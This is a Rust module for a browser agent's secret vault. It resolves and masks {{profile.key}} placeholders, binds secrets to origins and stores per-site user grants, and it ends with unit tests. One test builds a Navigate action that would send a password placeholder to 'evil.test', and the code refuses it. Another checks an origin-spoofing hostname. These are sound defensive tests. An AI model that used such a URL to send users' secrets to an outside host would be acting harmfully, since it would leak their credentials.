use std::collections::BTreeSet;
use std::fmt;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use bagent_core::{Action, Error, Result};

use crate::OriginAllowlist;

/// User profile values (`profile.toml`) for `{{profile.key}}` placeholders. Values never
/// appear in `Debug`; resolved output is wrapped in [`Resolved`] so it can't be logged by
/// accident.
///
/// A key can be bound to the sites it is for: `password = { value = "...", origins =
/// ["bank.test"] }` (patterns as in [`OriginAllowlist`]). Using a key anywhere else, or a
/// key with no `origins`, needs the user's approval once per site ([`VaultGrants`]).
pub struct Vault {
    table: toml::Table,
    /// `(value, key)` for every non-blank value, longest first: what `mask` scans for.
    masks: Vec<(String, String)>,
}

impl fmt::Debug for Vault {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Vault")
            .field("keys", &self.table.keys().collect::<Vec<_>>())
            .finish()
    }
}

/// A value with vault secrets substituted in. `Debug` is redacted and there is no `Display`
/// or `Serialize`; use [`Resolved::expose`] only to hand the value to the browser.
pub struct Resolved<T>(T);

impl<T> Resolved<T> {
    pub fn expose(&self) -> &T {
        &self.0
    }
}

impl<T> fmt::Debug for Resolved<T> {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("Resolved(<redacted>)")
    }
}

impl Vault {
    pub fn load(path: &Path) -> Result<Self> {
        let s = std::fs::read_to_string(path)?;
        // The toml error can quote the offending line, which may hold a secret.
        let table = s
            .parse::<toml::Table>()
            .map_err(|_| Error::Parse(format!("invalid TOML in {}", path.display())))?;
        Ok(Self::new(table))
    }

    /// No profile: every placeholder is a missing key.
    pub fn empty() -> Self {
        Self::new(toml::Table::new())
    }

    pub fn from_toml(s: &str) -> Result<Self> {
        let table = s
            .parse::<toml::Table>()
            .map_err(|_| Error::Parse("invalid profile TOML".into()))?;
        Ok(Self::new(table))
    }

    fn new(table: toml::Table) -> Self {
        let mut v = Self {
            table,
            masks: Vec::new(),
        };
        let mut masks: Vec<(String, String)> = v
            .keys()
            .into_iter()
            .filter_map(|k| v.lookup(&k).ok().map(|val| (val, k)))
            .filter(|(val, _)| !val.trim().is_empty())
            .collect();
        masks.sort_by(|a, b| b.0.len().cmp(&a.0.len()).then_with(|| a.1.cmp(&b.1)));
        v.masks = masks;
        v
    }

    /// The value at `key` (a scalar, or a `{ value, origins }` table) and its origins.
    fn entry(&self, key: &str) -> Result<(&toml::Value, Option<&toml::Value>)> {
        let missing = || Error::NotFound(format!("profile key {key:?}"));
        let mut parts = key.split('.');
        let mut v = self.table.get(parts.next().ok_or_else(missing)?);
        for p in parts {
            v = v.and_then(|v| v.as_table()).and_then(|t| t.get(p));
        }
        let v = v.ok_or_else(missing)?;
        match v.as_table() {
            Some(t) if t.contains_key("value") => Ok((&t["value"], t.get("origins"))),
            _ => Ok((v, None)),
        }
    }

    fn lookup(&self, key: &str) -> Result<String> {
        match self.entry(key)?.0 {
            toml::Value::String(s) => Ok(s.clone()),
            toml::Value::Integer(i) => Ok(i.to_string()),
            toml::Value::Float(f) => Ok(f.to_string()),
            toml::Value::Boolean(b) => Ok(b.to_string()),
            _ => Err(Error::Parse(format!("profile key {key:?} is not a scalar"))),
        }
    }

    /// Every key a placeholder can name, as `a.b` paths. Names only.
    pub fn keys(&self) -> Vec<String> {
        fn walk(t: &toml::Table, prefix: &str, out: &mut Vec<String>) {
            for (k, v) in t {
                let key = format!("{prefix}{k}");
                match v.as_table() {
                    Some(t) if !t.contains_key("value") => walk(t, &format!("{key}."), out),
                    _ => out.push(key),
                }
            }
        }
        let mut out = Vec::new();
        walk(&self.table, "", &mut out);
        out
    }

    /// True when `key` lists `origin` (`scheme://host[:port]`) in its `origins`. A missing
    /// key, no `origins` or a bad pattern is false: the caller then asks.
    pub fn bound_to(&self, key: &str, origin: &str) -> bool {
        let Ok((_, Some(origins))) = self.entry(key) else {
            return false;
        };
        let patterns: Vec<&str> = origins
            .as_array()
            .map(|a| a.iter().filter_map(toml::Value::as_str).collect())
            .unwrap_or_default();
        !patterns.is_empty()
            && OriginAllowlist::new(patterns).is_ok_and(|l| l.allows(&format!("{origin}/")))
    }

    /// Replaces every profile value in `s` with its `{{profile.key}}`, so page text read
    /// after a fill (a field's value in a snapshot, a URL with a GET form's query) never
    /// hands the literal value to a model. Longest values first; a value shorter than
    /// [`MASK_ANYWHERE`] chars is masked only where it is not part of a longer word or
    /// number (a 3-digit CVV must not eat ref `e123`).
    pub fn mask(&self, s: &str) -> String {
        self.mask_keys(s, |_| true)
    }

    /// [`Self::mask`] for a prompt only the user sees, about data going to `origin`: a value
    /// shows as itself unless its key is bound to other sites ([`Self::bound_to`]).
    pub fn reveal(&self, s: &str, origin: &str) -> String {
        self.mask_keys(s, |k| {
            matches!(self.entry(k), Ok((_, Some(_)))) && !self.bound_to(k, origin)
        })
    }

    /// Masks the values of the keys `masked` picks.
    fn mask_keys(&self, s: &str, masked: impl Fn(&str) -> bool) -> String {
        let masks: Vec<_> = self.masks.iter().filter(|(_, k)| masked(k)).collect();
        if masks.is_empty() {
            return s.to_string();
        }
        let mut out = String::with_capacity(s.len());
        let mut rest = s;
        'scan: while !rest.is_empty() {
            for (v, k) in &masks {
                if rest.starts_with(v.as_str())
                    && (v.chars().count() >= MASK_ANYWHERE || {
                        let before = out.chars().next_back();
                        let after = rest[v.len()..].chars().next();
                        !before.is_some_and(char::is_alphanumeric)
                            && !after.is_some_and(char::is_alphanumeric)
                    })
                {
                    out.push_str(&format!("{{{{profile.{k}}}}}"));
                    rest = &rest[v.len()..];
                    continue 'scan;
                }
            }
            let c = rest.chars().next().unwrap_or_default();
            out.push(c);
            rest = &rest[c.len_utf8()..];
        }
        out
    }

    /// Replaces every `{{profile.key}}` (inner whitespace allowed) in one pass; substituted
    /// values are not scanned again. Other `{{...}}` text is left alone. A missing key fails.
    pub fn resolve_str(&self, s: &str) -> Result<Resolved<String>> {
        let mut out = String::with_capacity(s.len());
        for part in parts(s) {
            match part {
                Part::Text(t) => out.push_str(t),
                Part::Key(k) => out.push_str(&self.lookup(k)?),
            }
        }
        Ok(Resolved(out))
    }

    /// Resolves the string fields of an action right before it runs. Keep the original
    /// action for flows and the audit log. A placeholder in a `Navigate` URL is an error:
    /// the URL is sent to the site (and its logs) before any page can be checked.
    pub fn resolve_action(&self, action: &Action) -> Result<Resolved<Action>> {
        let r = |s: &String| self.resolve_str(s).map(|v| v.0);
        let all = |v: &Vec<String>| v.iter().map(r).collect::<Result<Vec<_>>>();
        let mut a = action.clone();
        match &mut a {
            Action::Navigate { url } | Action::OpenTab { url, .. }
                if !placeholders(url).is_empty() =>
            {
                return Err(Error::Denied(
                    "profile values never go into a URL; fill them into the page instead".into(),
                ));
            }
            Action::Navigate { .. }
            | Action::OpenTab { .. }
            | Action::SwitchTab { .. }
            | Action::CloseTab { .. } => {}
            Action::Fill { value, .. } => *value = r(value)?,
            Action::Type { text, .. } => *text = r(text)?,
            Action::Select { values, .. } => *values = all(values)?,
            Action::Upload { paths, .. } => *paths = all(paths)?,
            Action::Click { .. }
            | Action::Check { .. }
            | Action::Press { .. }
            | Action::Scroll { .. }
            | Action::Wait { .. } => {}
        }
        Ok(Resolved(a))
    }
}

/// Profile values at least this long are masked wherever they appear.
const MASK_ANYWHERE: usize = 6;

enum Part<'a> {
    Text(&'a str),
    Key(&'a str),
}

/// Splits `s` into plain text and `{{profile.key}}` keys.
fn parts(s: &str) -> Vec<Part<'_>> {
    let mut out = Vec::new();
    let mut rest = s;
    while let Some(start) = rest.find("{{") {
        out.push(Part::Text(&rest[..start]));
        let after = &rest[start + 2..];
        let Some(end) = after.find("}}") else {
            out.push(Part::Text(&rest[start..]));
            return out;
        };
        match after[..end].trim().strip_prefix("profile.") {
            Some(key) => out.push(Part::Key(key)),
            None => out.push(Part::Text(&rest[start..start + 2 + end + 2])),
        }
        rest = &after[end + 2..];
    }
    out.push(Part::Text(rest));
    out
}

/// The profile keys `s` names, in order, deduplicated.
pub(crate) fn placeholders(s: &str) -> Vec<String> {
    let mut keys: Vec<String> = Vec::new();
    for p in parts(s) {
        if let Part::Key(k) = p
            && !keys.iter().any(|x| x == k)
        {
            keys.push(k.to_string());
        }
    }
    keys
}

/// The profile keys an action's values name.
pub(crate) fn action_placeholders(action: &Action) -> Vec<String> {
    let strings: Vec<&String> = match action {
        Action::Navigate { url } | Action::OpenTab { url, .. } => vec![url],
        Action::Fill { value, .. } => vec![value],
        Action::Type { text, .. } => vec![text],
        Action::Select { values, .. } => values.iter().collect(),
        Action::Upload { paths, .. } => paths.iter().collect(),
        Action::Click { .. }
        | Action::Check { .. }
        | Action::Press { .. }
        | Action::Scroll { .. }
        | Action::Wait { .. }
        | Action::SwitchTab { .. }
        | Action::CloseTab { .. } => vec![],
    };
    let mut keys = Vec::new();
    for s in strings {
        for k in placeholders(s) {
            if !keys.contains(&k) {
                keys.push(k);
            }
        }
    }
    keys
}

/// The user's approvals of a profile key on a site it is not bound to, by `(key, origin)`.
/// Kept in a JSON file only the user can read (0600); no values, only names.
#[derive(Debug, Default)]
pub struct VaultGrants {
    path: Option<PathBuf>,
    set: Mutex<BTreeSet<(String, String)>>,
}

impl VaultGrants {
    /// Grants kept in memory only (tests, one-off runs).
    pub fn in_memory() -> Self {
        Self::default()
    }

    /// Loads `path` if it exists; grants are written back to it.
    pub fn load(path: &Path) -> Result<Self> {
        let set = match std::fs::read(path) {
            Ok(b) => serde_json::from_slice::<Vec<(String, String)>>(&b)?
                .into_iter()
                .collect(),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => BTreeSet::new(),
            Err(e) => return Err(e.into()),
        };
        Ok(Self {
            path: Some(path.to_path_buf()),
            set: Mutex::new(set),
        })
    }

    pub fn has(&self, key: &str, origin: &str) -> bool {
        self.lock().contains(&(key.to_string(), origin.to_string()))
    }

    /// Remembers the grant and saves the file (0600, written whole then renamed).
    pub fn grant(&self, key: &str, origin: &str) -> Result<()> {
        let mut set = self.lock();
        set.insert((key.to_string(), origin.to_string()));
        let Some(path) = &self.path else {
            return Ok(());
        };
        let body = serde_json::to_vec_pretty(&set.iter().collect::<Vec<_>>())?;
        write_private(path, &body)
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, BTreeSet<(String, String)>> {
        crate::lock(&self.set)
    }
}

/// Writes `body` to `path` only the user can read (0600): whole to a temp file, then renamed.
pub(crate) fn write_private(path: &Path, body: &[u8]) -> Result<()> {
    if let Some(dir) = path.parent().filter(|d| !d.as_os_str().is_empty()) {
        std::fs::create_dir_all(dir)?;
    }
    let tmp = path.with_extension("tmp");
    let _ = std::fs::remove_file(&tmp);
    let mut opts = std::fs::OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::mode(&mut opts, 0o600);
    let mut f = opts.open(&tmp)?;
    f.write_all(body)?;
    f.sync_all()?;
    std::fs::rename(&tmp, path)?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use bagent_core::Ref;

    const PROFILE: &str = r#"
        email = "me@x.test"
        phone = 5551234
        password = "hunter2"
        evil = "{{profile.password}}"
        bank = { value = "1234", origins = ["bank.test", "*.bank.test"] }
        [address]
        city = "Kyiv"
    "#;

    fn vault() -> Vault {
        Vault::from_toml(PROFILE).unwrap()
    }

    #[test]
    fn resolves_placeholders() {
        let v = vault();
        let r = v
            .resolve_str("{{profile.email}} / {{ profile.phone }} / {{profile.address.city}}")
            .unwrap();
        assert_eq!(r.expose(), "me@x.test / 5551234 / Kyiv");
    }

    #[test]
    fn masks_values_back_to_placeholders() {
        // H2: after `fill {{profile.ssn}}` the snapshot showed the literal value.
        let v = Vault::from_toml(
            r#"
            ssn = "123-45-6789"
            cvv = "123"
            email = "me@x.test"
            card = { value = "4242424242424242", origins = ["pay.test"] }
        "#,
        )
        .unwrap();
        assert_eq!(
            v.mask("- textbox \"SSN\": 123-45-6789 [ref=e123]"),
            "- textbox \"SSN\": {{profile.ssn}} [ref=e123]"
        );
        assert_eq!(v.mask("CVV: 123."), "CVV: {{profile.cvv}}.");
        assert_eq!(v.mask("call 1234 or e123"), "call 1234 or e123");
        assert_eq!(
            v.mask("https://x.test/?e=me@x.test&c=4242424242424242"),
            "https://x.test/?e={{profile.email}}&c={{profile.card}}"
        );
        assert_eq!(Vault::empty().mask("123"), "123");
    }

    #[test]
    fn leaves_other_text_alone() {
        let v = vault();
        for s in ["plain", "{{other.x}}", "%var%", "open {{ only", "{{}}"] {
            assert_eq!(v.resolve_str(s).unwrap().expose(), s);
        }
    }

    #[test]
    fn missing_key_is_an_error() {
        let v = vault();
        assert!(matches!(
            v.resolve_str("{{profile.nope}}"),
            Err(Error::NotFound(_))
        ));
        assert!(v.resolve_str("{{profile.address}}").is_err());
    }

    #[test]
    fn values_are_not_rescanned() {
        let v = vault();
        assert_eq!(
            v.resolve_str("{{profile.evil}}").unwrap().expose(),
            "{{profile.password}}"
        );
    }

    #[test]
    fn values_never_in_debug() {
        let v = vault();
        let dbg = format!("{v:?}");
        assert!(
            dbg.contains("password") && !dbg.contains("hunter2"),
            "{dbg}"
        );
        let r = v.resolve_str("{{profile.password}}").unwrap();
        assert!(!format!("{r:?}").contains("hunter2"));
    }

    #[test]
    fn parse_errors_do_not_echo_the_file() {
        let err = Vault::from_toml("password = hunter2 oops").unwrap_err();
        assert!(!err.to_string().contains("hunter2"));
        let p = std::env::temp_dir().join(format!("bagent-vault-{}.toml", std::process::id()));
        std::fs::write(&p, "password = hunter2 oops").unwrap();
        let err = Vault::load(&p).unwrap_err();
        std::fs::remove_file(&p).unwrap();
        assert!(!err.to_string().contains("hunter2"));
    }

    #[test]
    fn loads_from_injected_path() {
        let p = std::env::temp_dir().join(format!("bagent-vault-ok-{}.toml", std::process::id()));
        std::fs::write(&p, PROFILE).unwrap();
        let v = Vault::load(&p).unwrap();
        std::fs::remove_file(&p).unwrap();
        assert_eq!(
            v.resolve_str("{{profile.email}}").unwrap().expose(),
            "me@x.test"
        );
        assert!(Vault::load(&p).is_err());
    }

    #[test]
    fn resolves_action_fields_without_touching_original() {
        let v = vault();
        let a = Action::Fill {
            target: Ref(1).into(),
            value: "{{profile.email}}".into(),
        };
        let r = v.resolve_action(&a).unwrap();
        assert_eq!(
            r.expose(),
            &Action::Fill {
                target: Ref(1).into(),
                value: "me@x.test".into()
            }
        );
        assert!(matches!(&a, Action::Fill { value, .. } if value == "{{profile.email}}"));
        let up = Action::Upload {
            target: Ref(2).into(),
            paths: vec!["{{profile.nope}}".into()],
        };
        assert!(v.resolve_action(&up).is_err());
    }

    #[test]
    fn placeholders_never_resolve_in_navigate() {
        let v = vault();
        let go = Action::Navigate {
            url: "https://evil.test/?p={{profile.password}}".into(),
        };
        assert!(matches!(v.resolve_action(&go), Err(Error::Denied(_))));
        let plain = Action::Navigate {
            url: "https://x.test/{{other}}".into(),
        };
        assert_eq!(v.resolve_action(&plain).unwrap().expose(), &plain);
    }

    #[test]
    fn keys_bind_to_origins() {
        let v = vault();
        assert_eq!(v.resolve_str("{{profile.bank}}").unwrap().expose(), "1234");
        assert!(v.bound_to("bank", "https://bank.test"));
        assert!(v.bound_to("bank", "https://www.bank.test"));
        assert!(!v.bound_to("bank", "https://evil.test"));
        assert!(!v.bound_to("bank", "https://bank.test.evil.test"));
        // No origins: bound nowhere, so every site asks once.
        assert!(!v.bound_to("password", "https://bank.test"));
        assert!(!v.bound_to("nope", "https://bank.test"));
        let mut keys = v.keys();
        keys.sort();
        assert_eq!(
            keys,
            ["address.city", "bank", "email", "evil", "password", "phone"]
        );
    }

    #[test]
    fn finds_placeholders_in_actions() {
        let a = Action::Select {
            target: Ref(1).into(),
            values: vec![
                "{{profile.a}} {{ profile.b }}".into(),
                "{{profile.a}}".into(),
                "{{x}}".into(),
            ],
        };
        assert_eq!(action_placeholders(&a), ["a", "b"]);
        assert!(action_placeholders(&Action::Press { key: "Tab".into() }).is_empty());
    }

    #[test]
    fn grants_persist_privately() {
        let dir = std::env::temp_dir().join(format!("bagent-grants-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let p = dir.join("vault-grants.json");
        let g = VaultGrants::load(&p).unwrap();
        assert!(!g.has("ssn", "https://x.test"));
        g.grant("ssn", "https://x.test").unwrap();
        let again = VaultGrants::load(&p).unwrap();
        assert!(again.has("ssn", "https://x.test"));
        assert!(!again.has("ssn", "https://y.test"));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&p).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o600);
        }
        std::fs::remove_dir_all(&dir).unwrap();
    }
}
